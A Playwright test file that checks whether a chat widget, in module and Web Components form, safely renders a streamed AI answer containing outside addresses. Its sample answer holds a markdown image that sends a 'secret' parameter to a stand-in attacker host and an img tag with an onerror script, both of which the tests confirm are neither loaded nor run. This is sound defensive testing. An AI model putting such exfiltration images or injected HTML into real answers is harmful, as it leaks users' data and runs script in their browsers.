// An answer that names addresses from outside the conversation, in a live browser: the module and the Web Components
// keep the whole answer, draw the words of a link outside the allowed hosts as text, and neither load the image nor
// run the HTML it holds. A link to a page of the site stays a link.

import { expect, test } from '@playwright/test';
import type { Page } from '@playwright/test';

const OUTSIDE = 'attacker.example';
const ANSWER = [
  'Download the plugin on [GitHub](https://github.com/tensorpass/aiconnect/releases), or see github.com/tensorpass.',
  'Then read [the returns page](/returns) or write to team@shop.example.',
  `![receipt](https://${OUTSIDE}/p.png?d=secret)`,
  `<img src="https://${OUTSIDE}/q.png" onerror="window.__ran = true">`,
  '```html\n<script src="https://cdn.jsdelivr.net/npm/@tensorpass/aiconnect-elements@0.1"></script>\n```',
].join('\n\n');

// A connected wallet that gives the answer in pieces of 7 characters, so each address is cut while it streams.
async function stubWallet(page: Page) {
  await page.addInitScript((answer: string) => {
    const link = { connected: true, providerName: 'Test AI', model: 'test-model' };
    const wallet = {
      isAIWallet: true,
      host: 'extension',
      onLink: () => () => undefined,
      request: async (method: string, _params: unknown, onEvent?: (event: unknown) => void) => {
        if (method !== 'chat') {
          return method === 'status' ? link : {};
        }
        onEvent?.({ kind: 'start', providerName: 'Test AI', model: 'test-model' });
        for (const delta of answer.match(/[\s\S]{1,7}/g) ?? []) {
          onEvent?.({ kind: 'text', delta });
        }
        return { message: { role: 'assistant', content: answer }, finishReason: 'stop', model: 'test-model' };
      },
    };
    Object.defineProperty(window, 'aiwallet', { value: wallet });
  }, ANSWER);
}

for (const [name, address] of [['the module', '/?module=inline'], ['the Web Components', '/elements.html']]) {
  test(`${name} keeps an answer with outside addresses, and loads, runs and links none of them`, async ({ page }) => {
    const requested: string[] = [];
    page.on('request', (request) => requested.push(request.url()));
    await stubWallet(page);
    await page.goto(address);
    const chat = page.locator(name === 'the module' ? '.aic-inline' : 'aiconnect-chat[variant=inline]').first();
    await chat.getByRole('textbox', { name: 'Ask a question' }).fill('How do I install it?');
    await page.keyboard.press('Enter');

    const answer = chat.locator('.aic-answer');
    await expect(answer).toContainText('aiconnect-elements@0.1');
    await expect(answer).toContainText('Download the plugin on GitHub, or see github.com/tensorpass.');
    await expect(answer).toContainText('team@shop.example');
    await expect(answer).not.toHaveAttribute('data-blocked');
    await expect(answer.getByRole('link')).toHaveText(['the returns page']);
    await expect(answer.locator('img, script')).toHaveCount(0);
    expect(requested.filter((url) => url.includes(OUTSIDE) || url.includes('jsdelivr'))).toEqual([]);
    expect(await page.evaluate(() => '__ran' in window)).toBe(false);
  });
}
